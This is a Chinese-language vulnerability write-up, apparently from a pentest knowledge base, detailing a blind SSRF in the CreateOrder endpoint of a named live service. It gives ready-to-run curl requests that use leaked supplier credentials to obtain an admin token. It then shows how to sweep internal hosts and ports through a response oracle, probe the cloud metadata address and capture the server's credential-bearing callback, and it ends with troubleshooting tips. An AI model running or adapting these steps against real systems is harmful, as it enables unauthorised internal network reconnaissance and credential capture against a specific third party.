# mgapi.keledge.com /Simulation/CreateOrder ServerUrl 服务端请求伪造（盲 SSRF + 内网端口三态 oracle）

## 原理
CreateOrder 接口的 ServerUrl 参数由服务端发起 HTTP 连接：服务端向 ServerUrl 拼接 /Passport/Login 发出带 X_Public_Token 签名的 POST 请求，回连源地址即 220.181.178.12 自身。响应差异形成三态 oracle，可用于内网横向端口探测。

## 三态判据
| 响应 | 含义 |
|------|------|
| Code=21「由于目标计算机积极拒绝，无法连接」 | 端口关闭 / TCP 拒绝 |
| Code=14「账号错误」 | 端口开放且有 HTTP 服务，/Passport/Login 响应被解析 |
| Code=21 超时 | 地址不可达（如 169.254.169.254 无云元数据） |

## 前置条件
1. 管理员 JWT（IsAdmin=true）：POST /Passport/Login 登录获得，账号/密码见知识库 id=526（/Organization/Detail 供应商凭据泄露，已脱敏）。
2. 供应商凭据 account/password/Secret：同样来自 id=526 / id=548，已脱敏。

## 复现步骤

### 1. 取管理员令牌
POST /Passport/Login，multipart/form-data：account=<供应商账号> & password=<供应商密码> & passwordType=default
→ HTTP 200，Data.AccessToken=<JWT IsAdmin=true>

### 2. 端口关闭对照（证明服务端确实发起连接）
curl -sk -X POST https://mgapi.keledge.com/Simulation/CreateOrder \
  -F 'X_Public_AccessToken=<adminJWT>' \
  -F 'ServerUrl=http://127.0.0.1:9999/' \
  -F 'ContentId=1111638571162271744' \
  -F 'account=<供应商账号>' -F 'password=<供应商密码>' -F 'Secret=<供应商Secret>'
→ {"Success":false,"Code":21,"Description":"由于目标计算机积极拒绝，无法连接"}

### 3. 开放端口判定
ServerUrl=http://127.0.0.1:80/ → {"Success":false,"Code":14,"Description":"账号错误"}

### 4. 内网横向探测
ServerUrl=http://220.181.178.10/（及 .11/.12/.13/.3）→ Code=14「账号错误」，证明该网段多主机开放 HTTP 且跑 keledge API。
ServerUrl=http://169.254.169.254/latest/meta-data/ → Code=21 超时（非云主机，无元数据）。

### 5. 回连取证
监听器捕获服务端真实回连：POST /cb/Passport/Login，body 含 X_Public_ApiVersion=1.0 & X_Public_AppId=65 & account=<REDACTED> & password=<REDACTED> & X_Public_Token=<REDACTED 签名>。

## 失败常见原因
- adminJWT 缺失/过期/伪造失败 → 返回鉴权错误（非连接错误），需先确认令牌 IsAdmin=true。
- ServerUrl 末尾路径拼接不对（服务端会拼 /Passport/Login），注意保留结尾 /。
- 探测端口非 HTTP 服务 → 返回连接拒绝或超时，无法区分服务类型。
- 部分内网网段被防火墙拦截 → Code=21 超时，需换网段。